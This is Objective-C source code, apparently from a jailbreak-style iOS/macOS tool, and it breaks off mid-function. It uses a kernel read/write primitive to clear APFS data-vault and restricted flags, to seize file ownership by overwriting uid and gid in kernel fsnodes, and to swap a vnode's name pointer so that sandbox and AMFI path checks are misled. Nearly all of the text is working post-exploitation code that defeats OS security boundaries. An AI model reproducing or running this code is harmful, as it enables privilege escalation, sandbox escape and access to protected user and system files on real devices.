static BOOL FsnodeForPath(SandboxWalk *walk, uint64_t proc, NSString *path,
                          const struct stat *st, uint64_t *fsnodeOut,
                          int *pinOut) {
    *pinOut = -1;
    if (st) {
        int fd = open(path.fileSystemRepresentation,
                      O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
        if (fd >= 0) {
            struct stat opened;
            uint64_t vnode = 0, fsnode = 0;
            FsnodeSummary summary = {0};
            if (fstat(fd, &opened) == 0 &&
                opened.st_ino == st->st_ino &&
                opened.st_dev == st->st_dev &&
                VnodeForDescriptor(walk, proc, fd, &vnode) &&
                ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode,
                            "v_data") &&
                ReadFsnodeSummary(walk, fsnode, &summary) &&
                summary.ino == (uint64_t)st->st_ino &&
                summary.uid == (uint32_t)st->st_uid &&
                summary.gid == (uint32_t)st->st_gid &&
                summary.mode == (uint16_t)st->st_mode &&
                FsnodeFlagsEquivalent(summary.flags,
                                      (uint32_t)st->st_flags)) {
                *fsnodeOut = fsnode;
                *pinOut = fd;
                return YES;
            }
            close(fd);
        }
        // The descriptor route failed (for example mode 0600 of another
        // user); the lstat above just populated the name cache.
    }
    if (walk->failure) return NO;
    if (FsnodeFromParentWalk(walk, proc, path, st, fsnodeOut, pinOut)) {
        return YES;
    }
    if (walk->failure) return NO;
    return FsnodeFromRootWalk(walk, proc, path, st, fsnodeOut, pinOut);
}

// Confirm the fsnode fields used below against a path that lstat can read.
// This catches any future APFS layout shift before a protected inode is
// modified.
static BOOL ValidateFsnodeLayout(SandboxWalk *walk, uint64_t proc) {
    struct stat st;
    if (lstat("/", &st) != 0) {
        return Fail(walk, @"flags: lstat / failed (errno %d)", errno);
    }
    int fd = open("/", O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) return Fail(walk, @"flags: open / failed (errno %d)", errno);
    uint64_t vnode = 0, fsnode = 0;
    FsnodeSummary summary = {0};
    BOOL ok = VnodeForDescriptor(walk, proc, fd, &vnode) &&
        ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode, "v_data") &&
        ReadFsnodeSummary(walk, fsnode, &summary);
    close(fd);
    if (!ok) return NO;
    // Verify the identity fields before calibrating the flags offset. The
    // flags field itself is not trustworthy until calibration finds it.
    if (summary.ino != (uint64_t)st.st_ino ||
        summary.uid != (uint32_t)st.st_uid ||
        summary.gid != (uint32_t)st.st_gid ||
        summary.mode != (uint16_t)st.st_mode) {
        return Fail(walk, @"flags: root fsnode identity mismatch (kernel ino "
                    @"%llu uid %u gid %u mode %o, stat ino %llu uid %u gid %u "
                    @"mode %o)",
                    summary.ino, summary.uid, summary.gid, summary.mode,
                    (uint64_t)st.st_ino, st.st_uid, st.st_gid,
                    (uint16_t)st.st_mode);
    }
    // Calibrate the bsd_flags offset against a container file whose flags
    // we can change with lchflags. Two distinct flag values must both track
    // the same unique 32-bit field before any write is allowed.
    NSString *cal = [NSTemporaryDirectory()
        stringByAppendingPathComponent:
            [NSString stringWithFormat:@".vesper_fsnode_cal_%d", getpid()]];
    const char *calPath = cal.fileSystemRepresentation;
    unlink(calPath);
    int cfd = open(calPath, O_RDWR | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
    if (cfd < 0) {
        return Fail(walk, @"flags: calibration file open failed (errno %d)",
                    errno);
    }
    close(cfd);
    uint32_t values[2] = {0x8000, 0x0001};
    uint64_t candidates[16] = {0};
    unsigned candidateCount = 0;
    uint32_t secondValue = 0;
    for (unsigned v = 0; v < 2 && candidateCount == 0; ++v) {
        uint32_t value = values[v];
        if (lchflags(calPath, value) != 0) continue;
        struct stat calStat;
        if (lstat(calPath, &calStat) != 0 ||
            (uint32_t)calStat.st_flags != value) continue;
        int ffd = open(calPath, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
        if (ffd < 0) continue;
        uint64_t cvnode = 0, cfsnode = 0;
        BOOL located = VnodeForDescriptor(walk, proc, ffd, &cvnode) &&
            ReadPointer(walk, cvnode + kVnodeDataOffset, &cfsnode,
                        "cal v_data");
        if (located) {
            uint64_t calIno = 0;
            if (!Read(walk, cfsnode + kFsnodeInoOffset, &calIno,
                      sizeof calIno, "cal ino") ||
                calIno != (uint64_t)calStat.st_ino) {
                located = NO;
            }
        }
        if (located) {
            unsigned found = 0;
            for (uint64_t off = kFsnodeFlagsScanStart;
                 off <= kFsnodeFlagsScanEnd && found < 16; off += 4) {
                uint32_t seen = 0;
                if (Peek(walk, cfsnode + off, &seen, sizeof seen) &&
                    (seen & ~kUnreportedFsFlags) == value) {
                    candidates[found++] = off;
                }
            }
            if (found) {
                candidateCount = found;
                secondValue = value == 0x8000 ? 0x0001 : 0x8000;
            }
        }
        close(ffd);
    }
    if (candidateCount > 0) {
        BOOL confirmed = NO;
        if (lchflags(calPath, secondValue) == 0) {
            struct stat calStat;
            if (lstat(calPath, &calStat) == 0 &&
                (uint32_t)calStat.st_flags == secondValue) {
                int ffd = open(calPath, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
                if (ffd >= 0) {
                    uint64_t cvnode = 0, cfsnode = 0;
                    BOOL located =
                        VnodeForDescriptor(walk, proc, ffd, &cvnode) &&
                        ReadPointer(walk, cvnode + kVnodeDataOffset,
                                    &cfsnode, "cal v_data");
                    if (located) {
                        uint64_t calIno = 0;
                        if (!Read(walk, cfsnode + kFsnodeInoOffset, &calIno,
                                  sizeof calIno, "cal ino") ||
                            calIno != (uint64_t)calStat.st_ino) {
                            located = NO;
                        }
                    }
                    if (located) {
                        unsigned kept = 0;
                        for (unsigned c = 0; c < candidateCount; ++c) {
                            uint32_t seen = 0;
                            if (Peek(walk, cfsnode + candidates[c], &seen,
                                     sizeof seen) &&
                                (seen & ~kUnreportedFsFlags) == secondValue) {
                                candidates[kept++] = candidates[c];
                            }
                        }
                        candidateCount = kept;
                        confirmed = YES;
                    }
                    close(ffd);
                }
            }
        }
        if (!confirmed) candidateCount = 0;
    }
    if (lchflags(calPath, 0) != 0) {
        Log(walk, @"flags: calibration cleanup lchflags failed (errno %d)",
            errno);
    }
    if (unlink(calPath) != 0) {
        Log(walk, @"flags: calibration cleanup unlink failed (errno %d)",
            errno);
    }
    if (candidateCount != 1) {
        return Fail(walk, @"flags: fsnode bsd_flags offset calibration "
                    @"inconclusive (candidates %u)", candidateCount);
    }
    gFsnodeFlagsOffset = candidates[0];
    gFsnodeFlagsCalibrated = YES;
    Log(walk, @"flags: calibrated fsnode bsd_flags offset 0x%llx",
        gFsnodeFlagsOffset);
    uint32_t rootFlags = 0;
    if (Read(walk, fsnode + gFsnodeFlagsOffset, &rootFlags,
             sizeof rootFlags, "root fsnode flags") &&
        !FsnodeFlagsEquivalent(rootFlags, (uint32_t)st.st_flags)) {
        // The root inode can carry APFS-internal bits that getattr does not
        // expose; lchflags calibration above already proved the offset.
        Log(walk, @"flags: note root fsnode flags 0x%x at 0x%llx, stat 0x%x",
            rootFlags, gFsnodeFlagsOffset, (uint32_t)st.st_flags);
    }
    return YES;
}

static BOOL StartFlagSession(SandboxWalk *walk, uint64_t *procOut,
                             BOOL *openedBulkOut) {
    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    *openedBulkOut = NO;
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        return Fail(walk, @"kernel read/write or the process layout is unavailable");
    }
    *openedBulkOut = info.bulkReadWindowSize != 0 &&
        krw_kread_bulk_session_begin() == KRWStatusOK;
    if (!FindSelfProc(walk, &layout, info.kernelSlide, procOut)) return NO;
    return ValidateFsnodeLayout(walk, *procOut);
}

static BOOL WriteFlagWordVerified(SandboxWalk *walk, uint64_t fsnode,
                                  uint32_t word, NSString **why) {
    if (!gFsnodeFlagsCalibrated) {
        if (why) *why = @"bsd_flags offset is not calibrated";
        return NO;
    }
    const uint64_t offset = FsnodeFlagsOffset();
    if (offset < kFsnodeFlagsScanStart ||
        offset > kFsnodeFlagsScanEnd) {
        if (why) *why = [NSString stringWithFormat:
            @"refusing unverified bsd_flags offset 0x%llx", offset];
        return NO;
    }
    uint32_t value = word;
    int status = krw_kwritebuf(fsnode + offset, &value, sizeof value);
    if (status != KRWStatusOK) {
        if (why) *why = [NSString stringWithFormat:
            @"write status %d: %@", status, krw_last_error() ?: @"unknown error"];
        return NO;
    }
    uint32_t checkWord = 0;
    if (!Peek(walk, fsnode + offset, &checkWord, sizeof checkWord)) {
        if (why) *why = @"readback failed";
        return NO;
    }
    if (checkWord != value) {
        if (why) *why = [NSString stringWithFormat:
            @"readback 0x%x expected 0x%x", checkWord, value];
        return NO;
    }
    return YES;
}

NSDictionary<NSString *, NSDictionary<NSString *, NSNumber *> *> *
krw_apfs_clear_blocking_flags(NSArray<NSString *> *paths,
                              krw_log_block_t logger,
                              NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableDictionary<NSString *, NSDictionary<NSString *, NSNumber *> *> *details =
        [NSMutableDictionary dictionary];
    NSMutableArray<NSDictionary *> *changed = [NSMutableArray array];
    const uint64_t start = mach_absolute_time();
    uint64_t proc = 0;
    BOOL openedSession = NO;
    if (StartFlagSession(walk, &proc, &openedSession)) {
        for (NSString *path in paths) {
            if (walk->failure) break;
            if (![path isKindOfClass:NSString.class] || !path.length) continue;
            const char *fsPath = path.fileSystemRepresentation;
            struct stat st;
            errno = 0;
            int statRC = lstat(fsPath, &st);
            int statErrno = errno;
            if (statRC == 0) {
                if ((st.st_flags & kBlockingFsFlags) == 0) continue;
            } else if (statErrno == ENOENT) {
                continue;
            } else if (statErrno != EPERM && statErrno != EACCES) {
                Log(walk, @"flags: skip %@ (lstat errno %d)", path, statErrno);
                continue;
            }
            uint64_t fsnode = 0;
            int pin = -1;
            if (!FsnodeForPath(walk, proc, path, statRC == 0 ? &st : NULL,
                               &fsnode, &pin)) {
                if (pin >= 0) close(pin);
                if (walk->failure) break;
                // A missing namecache entry or unverified fsnode must not
                // discard flag clears already applied to other paths. Leave
                // this path untouched and let the caller's staging/sandbox
                // fallback handle it.
                Log(walk, @"flags: no verified fsnode for %@ (lstat %d); "
                    @"skipping", path, statRC == 0 ? 0 : statErrno);
                continue;
            }
            uint32_t flagWord = 0;
            FsnodeSummary summary = {0};
            if (!Read(walk, fsnode + FsnodeFlagsOffset(), &flagWord,
                      sizeof flagWord, "fsnode flags") ||
                !ReadFsnodeSummary(walk, fsnode, &summary)) {
                close(pin);
                break;
            }
            const uint32_t oldFlags = flagWord;
            if (statRC == 0) {
                // FsnodeForPath already verified these against lstat; keep
                // the explicit check for clarity.
                if (summary.ino != (uint64_t)st.st_ino ||
                    summary.uid != (uint32_t)st.st_uid ||
                    summary.gid != (uint32_t)st.st_gid ||
                    summary.mode != (uint16_t)st.st_mode ||
                    !FsnodeFlagsEquivalent(oldFlags,
                                           (uint32_t)st.st_flags)) {
                    Fail(walk, @"flags: fsnode changed for %@", path);
                    close(pin);
                    break;
                }
            } else if (oldFlags == 0) {
                // No data-vault/restricted flag is set, so the EPERM did not
                // come from this layout. Refuse to write blindly and let the
                // caller continue with its staging fallback.
                Log(walk, @"flags: %@ lstat %d but fsnode flags are 0; "
                    @"protected denial is not a file flag (skipping)",
                    path, statErrno);
                close(pin);
                continue;
            }
            if ((oldFlags & kBlockingFsFlags) == 0) {
                close(pin);
                if (statRC != 0) {
                    Log(walk, @"flags: %@ lstat %d and fsnode flags 0x%x "
                        @"have no blocking bit (skipping)", path, statErrno,
                        oldFlags);
                }
                continue;
            }
            const uint32_t newFlags = oldFlags & ~kBlockingFsFlags;
            const uint32_t oldWord = oldFlags;
            const uint32_t newWord = newFlags;
            NSString *writeFailure = nil;
            if (!WriteFlagWordVerified(walk, fsnode, newWord,
                                       &writeFailure)) {
                NSString *rollbackFailure = nil;
                BOOL restored = WriteFlagWordVerified(walk, fsnode, oldWord,
                    &rollbackFailure);
                Fail(walk, @"flags: write failed for %@: %@ (flags 0x%x)",
                     path, writeFailure, oldFlags);
                if (!restored) {
                    AppendFailure(walk, @"flags: rollback failed for %@: %@",
                                  path, rollbackFailure);
                }
                close(pin);
                break;
            }
            struct stat after;
            errno = 0;
            int afterRC = lstat(fsPath, &after);
            int afterErrno = errno;
            if (afterRC != 0) {
                if (afterErrno != EPERM && afterErrno != EACCES) {
                    NSString *why = nil;
                    BOOL restored = WriteFlagWordVerified(walk, fsnode,
                        oldWord, &why);
                    Fail(walk, @"flags: %@ flags 0x%x -> 0x%x but lstat "
                         @"failed errno %d (%s)", path, oldFlags, newFlags,
                         afterErrno, strerror(afterErrno));
                    if (!restored) {
                        AppendFailure(walk,
                            @"flags: rollback failed for %@: %@", path, why);
                    }
                    close(pin);
                    break;
                }
                // Flags were verified cleared through the kernel readback,
                // but lstat still reports EPERM/EACCES. Keep the cleared
                // flags: the denial may be a sandbox path rule rather than
                // the inode (the caller can then use its staging fallback).
                Log(walk, @"flags: %@ flags 0x%x -> 0x%x kernel-verified, "
                    @"lstat still errno %d (%s); leaving flags cleared", path,
                    oldFlags, newFlags, afterErrno, strerror(afterErrno));
            } else if ((after.st_flags & kBlockingFsFlags) != 0 ||
                       !FsnodeFlagsEquivalent((uint32_t)after.st_flags,
                                              newFlags)) {
                NSString *why = nil;
                BOOL restored = WriteFlagWordVerified(walk, fsnode, oldWord,
                    &why);
                Fail(walk, @"flags: %@ flags readback stat 0x%x expected "
                     @"0x%x", path, (uint32_t)after.st_flags, newFlags);
                if (!restored) {
                    AppendFailure(walk, @"flags: rollback failed for %@: %@",
                                  path, why);
                }
                close(pin);
                break;
            }
            details[path] = @{
                @"uid": @(summary.uid), @"gid": @(summary.gid),
                @"mode": @(summary.mode), @"flags": @(oldFlags),
                @"ino": @(summary.ino)
            };
            [changed addObject:@{@"path": path, @"fsnode": @(fsnode),
                                 @"oldWord": @(oldWord), @"pin": @(pin)}];
            // oldWord is the 32-bit bsd_flags value.
            Log(walk, @"flags: %@ uid %u:%u mode 0%o flags 0x%x -> 0x%x "
                @"(lstat %@)", path, summary.uid, summary.gid,
                summary.mode, oldFlags, newFlags,
                afterRC == 0 ? @"accessible" : @"still denied");
        }
    }
    if (walk->failure && changed.count) {
        // Roll back earlier flag clears so a failed batch leaves no partial
        // state behind. Verify every restore and report any that did not
        // take effect.
        NSMutableArray<NSString *> *rollbackErrors = [NSMutableArray array];
        for (NSDictionary *item in [changed reverseObjectEnumerator]) {
            uint64_t fsnode = [item[@"fsnode"] unsignedLongLongValue];
            uint32_t oldWord = [item[@"oldWord"] unsignedIntValue];
            NSString *why = nil;
            if (WriteFlagWordVerified(walk, fsnode, oldWord, &why)) {
                Log(walk, @"flags: rolled back %@ after batch failure",
                    item[@"path"]);
            } else {
                [rollbackErrors addObject:[NSString stringWithFormat:
                    @"%@ (%@)", item[@"path"], why]];
            }
        }
        if (rollbackErrors.count) {
            AppendFailure(walk, @"flags: rollback failed for %@",
                [rollbackErrors componentsJoinedByString:@", "]);
        }
    }
    for (NSDictionary *item in changed) {
        int pin = [item[@"pin"] intValue];
        if (pin >= 0) close(pin);
    }
    if (openedSession) krw_kread_bulk_session_end();
    Log(walk, @"flags: cleared %lu of %lu path(s), %u kernel reads, %llu ms",
        (unsigned long)(walk->failure ? 0 : details.count),
        (unsigned long)paths.count, walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return walk->failure ? nil : details;
}

BOOL krw_apfs_set_flags(NSString *path, uint32_t flags, BOOL *changed,
                        krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    const uint64_t start = mach_absolute_time();
    BOOL result = NO;
    if (changed) *changed = NO;
    uint64_t proc = 0;
    BOOL openedSession = NO;
    if (StartFlagSession(walk, &proc, &openedSession)) {
        struct stat st;
        errno = 0;
        int statRC = lstat(path.fileSystemRepresentation, &st);
        int statErrno = errno;
        if (statRC != 0 && statErrno != EPERM && statErrno != EACCES) {
            Fail(walk, @"flags: cannot stat %@ (errno %d)", path, statErrno);
        } else {
            uint64_t fsnode = 0;
            int pin = -1;
            if (FsnodeForPath(walk, proc, path, statRC == 0 ? &st : NULL,
                              &fsnode, &pin)) {
                uint32_t flagWord = 0;
                FsnodeSummary summary = {0};
                if (Read(walk, fsnode + FsnodeFlagsOffset(), &flagWord,
                         sizeof flagWord, "fsnode flags") &&
                    ReadFsnodeSummary(walk, fsnode, &summary)) {
                    const uint32_t oldFlags = flagWord;
                    const uint32_t newWord = flags;
                    const uint32_t oldWord = flagWord;
                    if (oldFlags == flags) {
                        result = YES;
                    } else {
                        NSString *writeFailure = nil;
                        if (WriteFlagWordVerified(walk, fsnode, newWord,
                                                  &writeFailure)) {
                            result = YES;
                            if (changed) *changed = YES;
                            Log(walk, @"flags: %@ flags 0x%x -> 0x%x",
                                path, oldFlags, flags);
                        } else {
                            NSString *rollbackFailure = nil;
                            BOOL restored = WriteFlagWordVerified(walk,
                                fsnode, oldWord, &rollbackFailure);
                            Fail(walk, @"flags: write failed for %@: %@",
                                 path, writeFailure);
                            if (!restored) {
                                AppendFailure(walk,
                                    @"flags: rollback failed for %@: %@",
                                    path, rollbackFailure);
                            }
                        }
                    }
                }
                if (pin >= 0) close(pin);
            } else if (!walk->failure) {
                Fail(walk, @"flags: no verified fsnode for %@", path);
            }
        }
    }
    if (openedSession) krw_kread_bulk_session_end();
    Log(walk, @"flags: set %@ to 0x%x %@ (%u reads, %llu ms)", path,
        flags, result ? @"ok" : @"FAILED", walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return result;
}

static BOOL OwnOne(SandboxWalk *walk, uint64_t proc, NSString *path,
                   uid_t owner, gid_t group) {
    const char *fsPath = path.fileSystemRepresentation;
    struct stat st;
    if (lstat(fsPath, &st) != 0 || S_ISLNK(st.st_mode)) {
        Log(walk, @"own: skip %@ (errno %d or symlink)", path, errno);
        return NO;
    }
    if (st.st_uid == owner && (group == (gid_t)-1 || st.st_gid == group)) {
        return YES;
    }
    struct statfs volume;
    if (statfs(fsPath, &volume) != 0 || (volume.f_flags & MNT_RDONLY) ||
        strcmp(volume.f_fstypename, "apfs") != 0) {
        Log(walk, @"own: skip %@ (read-only or not APFS)", path);
        return NO;
    }
    // An open descriptor keeps the vnode alive for the whole change. Items
    // that cannot be opened (mode 0700/0600 of another user) are found
    // through the parent directory's name cache instead; the lstat() above
    // has just put them there.
    BOOL changed = NO;
    const char *route = "descriptor";
    uint64_t vnode = 0, fsnode = 0;
    uint64_t head[2] = {0, 0}, fields[2] = {0, 0};
    int fd = open(fsPath, O_RDONLY | O_NOFOLLOW);
    int parentFD = -1;
    do {
        if (fd >= 0) {
            struct stat opened;
            if (fstat(fd, &opened) != 0 || opened.st_ino != st.st_ino ||
                opened.st_dev != st.st_dev) break;
            if (!VnodeForDescriptor(walk, proc, fd, &vnode) ||
                !ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode,
                             "v_data")) break;
        } else {
            route = "name cache";
            NSString *parent = path.stringByDeletingLastPathComponent;
            parentFD = open(parent.fileSystemRepresentation,
                            O_RDONLY | O_DIRECTORY);
            struct stat again;
            if (parentFD < 0 || lstat(fsPath, &again) != 0 ||
                again.st_ino != st.st_ino) {
                Log(walk, @"own: cannot reach %@ (errno %d)", path, errno);
                break;
            }
            uint64_t parentVnode = 0;
            if (!VnodeForDescriptor(walk, proc, parentFD, &parentVnode)) break;
            if (!ChildFsnode(walk, parentVnode, st.st_ino, &fsnode)) {
                if (!walk->failure) {
                    Log(walk, @"own: %@ is not in the name cache", path);
                }
                break;
            }
        }
        if (!Read(walk, fsnode, head, sizeof head, "fsnode head") ||
            !Read(walk, fsnode + kFsnodeOwnerOffset, fields, sizeof fields,
                  "fsnode owner")) break;
        const uint64_t inode = head[kFsnodeInoOffset / 8];
        const uint32_t uid = (uint32_t)fields[0];
        const uint32_t gid = (uint32_t)(fields[0] >> 32);
        const uint16_t mode = (uint16_t)fields[1];
        if (inode != st.st_ino || uid != st.st_uid || gid != st.st_gid ||
            mode != (uint16_t)st.st_mode) {
            Fail(walk, @"own: inode layout mismatch for %@ (kernel ino %llu "
                 @"uid %u gid %u mode %o, stat ino %llu uid %u gid %u mode %o)",
                 path, inode, uid, gid, mode, (uint64_t)st.st_ino, st.st_uid,
                 st.st_gid, (uint16_t)st.st_mode);
            break;
        }
        // The group is kept so group-based access by other processes still
        // works. Group 0 moves with the owner: the qword then always exceeds
        // any small residue a zero carrier can leave, which the unsigned-max
        // half of the composed write would otherwise keep.
        const uint32_t newGroup = group != (gid_t)-1 ? group :
            (gid ? gid : owner);
        const uint64_t value = (uint64_t)owner | ((uint64_t)newGroup << 32);
        if (krw_kwritebuf(fsnode + kFsnodeOwnerOffset, &value, sizeof value)
                != KRWStatusOK) {
            Fail(walk, @"own: write failed for %@: %@", path, krw_last_error());
            break;
        }
        struct stat after;
        changed = lstat(fsPath, &after) == 0 && after.st_uid == owner;
        Log(walk, @"own: %@ uid %u:%u -> %u:%u via %s %@", path, uid, gid,
            changed ? after.st_uid : uid, changed ? after.st_gid : gid, route,
            changed ? @"ok" : @"NOT APPLIED");
    } while (0);
    if (fd >= 0) close(fd);
    if (parentFD >= 0) close(parentFD);
    return changed;
}

NSArray<NSString *> *krw_apfs_take_ownership(NSArray<NSString *> *paths,
                                             uid_t owner, gid_t group,
                                             krw_log_block_t logger,
                                             NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableArray<NSString *> *changed = [NSMutableArray array];
    const uint64_t start = mach_absolute_time();
    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return changed;
    }
    BOOL openedSession = info.bulkReadWindowSize != 0 &&
        krw_kread_bulk_session_begin() == KRWStatusOK;
    uint64_t proc = 0;
    if (FindSelfProc(walk, &layout, info.kernelSlide, &proc)) {
        for (NSString *path in paths) {
            // A failed kernel read or a layout mismatch ends the batch.
            if (walk->failure) break;
            if (OwnOne(walk, proc, path, owner, group)) {
                [changed addObject:path];
            }
        }
    }
    if (openedSession) krw_kread_bulk_session_end();
    Log(walk, @"own: %lu of %lu path(s), %u kernel reads, %llu ms",
        (unsigned long)changed.count, (unsigned long)paths.count, walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return changed;
}

#pragma mark - Directory vnode path window

// Temporarily replace one directory vnode's cached name pointer (v_name at
// vnode+0xb8) with the name pointer of another directory's vnode. Paths the
// kernel builds for children of `directory` (for sandbox/AMFI checks and
// vn_getpath) then read as if the directory were `standIn`, while namecache
// lookups still use the real directory entry. Adapted from FilzaJailed27's
// krw_bundle_window.
//
// Only the pointer inside the vnode is written. On H18/A19 the composed
// unsigned-max carrier reads four bytes 0x40 past its target; for a vnode that
// is vnode+0xf8, still inside the 0x100-byte vnode allocation, so the MTE tag
// check stays valid (unlike a small extension record or name string). When the
// replacement pointer is numerically greater than the original the atomic
// unsigned-max store is used directly (no transient NULL); otherwise the
// composed clear-then-max write is used. Both vnodes stay pinned by open
// directory descriptors for the life of the process.
static NSString *gPWDirectory;
static NSString *gPWStandIn;
static int gPWFD = -1;
static int gPWStandInFD = -1;
static uint64_t gPWSlot;
static uint64_t gPWOriginal;
static uint64_t gPWReplacement;

static BOOL PWNameSlot(SandboxWalk *walk, uint64_t proc, int fd,
                       const char *expected, uint64_t *slotOut,
                       uint64_t *rawOut) {
    uint64_t vnode = 0, raw = 0;
    const size_t length = strlen(expected);
    if (length < 1 || length > 200) return NO;
    if (!VnodeForDescriptor(walk, proc, fd, &vnode) ||
        !Read(walk, vnode + kVnodeNameOffset, &raw, sizeof raw, "v_name")) {
        return NO;
    }
    char text[256] = {0};
    const size_t textSize = (length + 8) & ~(size_t)7;
    if (textSize > sizeof text || !IsKernelPointer(Strip(raw)) ||
        !Read(walk, Strip(raw), text, textSize, "name text")) return NO;
    if (memcmp(text, expected, length + 1) != 0) {
        return Fail(walk, @"window: vnode+%#llx is not the name \"%s\"",
                    kVnodeNameOffset, expected);
    }
    *slotOut = vnode + kVnodeNameOffset;
    *rawOut = raw;
    return YES;
}

BOOL krw_path_window_is_open(NSString *directory) {
    if (![directory isKindOfClass:NSString.class] || !directory.length) {
        return NO;
    }
    const char *path = directory.fileSystemRepresentation;
    int fd = -1;
    if (gPWDirectory && [gPWDirectory isEqualToString:directory] &&
        gPWFD >= 0) {
        fd = gPWFD;
    } else {
        fd = open(path, O_RDONLY | O_DIRECTORY);
        if (fd < 0) return NO;
    }
    char seen[PATH_MAX] = "";
    BOOL known = fcntl(fd, F_GETPATH, seen) == 0;
    if (fd != gPWFD) close(fd);
    return known && strcmp(seen, path) != 0;
}

int krw_path_window(NSString *directory, NSString *standIn, BOOL open_,
                    uint64_t savedOriginal,
                    BOOL (^willOpen)(uint64_t original),
                    krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    int result = -1;
    if (![directory isKindOfClass:NSString.class] || !directory.length ||
        ![standIn isKindOfClass:NSString.class] || !standIn.length) {
        Fail(walk, @"window: invalid directory or stand-in");
        if (failure) *failure = walk->failure;
        return -1;
    }
    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return -1;
    }
    const BOOL sameWindow = gPWFD >= 0 && gPWStandInFD >= 0 &&
        gPWDirectory && [gPWDirectory isEqualToString:directory] &&
        gPWStandIn && [gPWStandIn isEqualToString:standIn];
    if (!sameWindow) {
        // Only one window pair is pinned at a time; the bridge closes a
        // window before switching directory or stand-in.
        if (gPWFD >= 0) close(gPWFD);
        if (gPWStandInFD >= 0) close(gPWStandInFD);
        gPWFD = gPWStandInFD = -1;
        gPWSlot = gPWOriginal = gPWReplacement = 0;
        gPWDirectory = [directory copy];
        gPWStandIn = [standIn copy];
        gPWFD = open(directory.fileSystemRepresentation,
                     O_RDONLY | O_DIRECTORY);
        gPWStandInFD = open(standIn.fileSystemRepresentation,
                            O_RDONLY | O_DIRECTORY);
        if (gPWFD < 0 || gPWStandInFD < 0) {
            int code = errno;
            if (gPWFD >= 0) close(gPWFD);
            if (gPWStandInFD >= 0) close(gPWStandInFD);
            gPWFD = gPWStandInFD = -1;
            gPWSlot = gPWOriginal = gPWReplacement = 0;
            gPWDirectory = nil;
            gPWStandIn = nil;
            Fail(walk, @"window: cannot open %@ or %@ (errno %d)",
                 directory, standIn, code);
            if (failure) *failure = walk->failure;
            return -1;
        }
    }
    BOOL openedSession = info.bulkReadWindowSize != 0 &&
        krw_kread_bulk_session_begin() == KRWStatusOK;
    do {
        if (!gPWSlot) {
            uint64_t proc = 0, vnode = 0, raw = 0, unused = 0, stand = 0;
            uint64_t text[4] = {0, 0, 0, 0};
            const char *name =
                directory.lastPathComponent.fileSystemRepresentation;
            const size_t nameLength = strlen(name);
            const size_t textSize = (nameLength + 8) & ~(size_t)7;
            if (!FindSelfProc(walk, &layout, info.kernelSlide, &proc) ||
                !PWNameSlot(walk, proc, gPWStandInFD,
                    standIn.lastPathComponent.fileSystemRepresentation,
                    &unused, &stand) ||
                !VnodeForDescriptor(walk, proc, gPWFD, &vnode) ||
                !Read(walk, vnode + kVnodeNameOffset, &raw, sizeof raw,
                      "v_name")) {
                if (!walk->failure) Fail(walk, @"window: names not located");
                break;
            }
            // An earlier run of the app may have left the name swapped (for
            // example if the process was killed while the window was open).
            // The original pointer was persisted before the write.
            if (raw == stand && savedOriginal) raw = savedOriginal;
            if (nameLength < 1 || textSize > sizeof text ||
                !IsKernelPointer(Strip(raw)) ||
                !Read(walk, Strip(raw), text, textSize, "name text")) {
                if (!walk->failure) Fail(walk, @"window: bad name pointer");
                break;
            }
            if (memcmp(text, name, nameLength + 1) != 0) {
                Fail(walk, @"window: vnode+%#llx is not the name \"%s\"",
                     kVnodeNameOffset, name);
                break;
            }
            gPWSlot = vnode + kVnodeNameOffset;
            gPWOriginal = raw;
            gPWReplacement = stand;
            gPWDirectory = [directory copy];
            gPWStandIn = [standIn copy];
            Log(walk, @"window: %@ slot %#llx name %#llx stand-in %#llx",
                directory, gPWSlot, gPWOriginal, gPWReplacement);
        }
        const uint64_t value = open_ ? gPWReplacement : gPWOriginal;
        if (open_ && willOpen && !willOpen(gPWOriginal)) {
            // Crash recovery could not be persisted; never swap the name.
            Fail(walk, @"window: crash-recovery record was not saved; refusing to open");
            break;
        }
        BOOL written = NO;
        for (int attempt = 0; attempt < 3 && !written; ++attempt) {
            uint64_t current = 0;
            if (!Read(walk, gPWSlot, &current, sizeof current,
                      "name slot before write")) break;
            if (current == value) {
                written = YES;
                break;
            }
            int status = KRWStatusInvalidArgument;
            if (value > current) {
                // The max carrier writes the exact value without a transient
                // zero, but it is unavailable on some transport profiles.
                status = krw_kmax64(gPWSlot, value);
            }
            if (status != KRWStatusOK) {
                status = krw_kwritebuf(gPWSlot, &value, sizeof value);
            }
            if (status != KRWStatusOK) {
                Log(walk, @"window: %s write attempt %d failed: %@",
                    open_ ? "open" : "close", attempt + 1, krw_last_error());
                usleep(100 * 1000);
                continue;
            }
            // H18 stores can become visible after the model load returns.
            for (int poll = 0; poll < 12 && !written; ++poll) {
                uint64_t seen = 0;
                if (Read(walk, gPWSlot, &seen, sizeof seen,
                         "name slot readback") && seen == value) {
                    written = YES;
                    break;
                }
                usleep(250 * 1000);
            }
        }
        if (!written) {
            // Never leave the slot with the wrong pointer: put the real name
            // back if it moved.
            uint64_t current = 0;
            if (Read(walk, gPWSlot, &current, sizeof current,
                     "name slot restore") && current != gPWOriginal) {
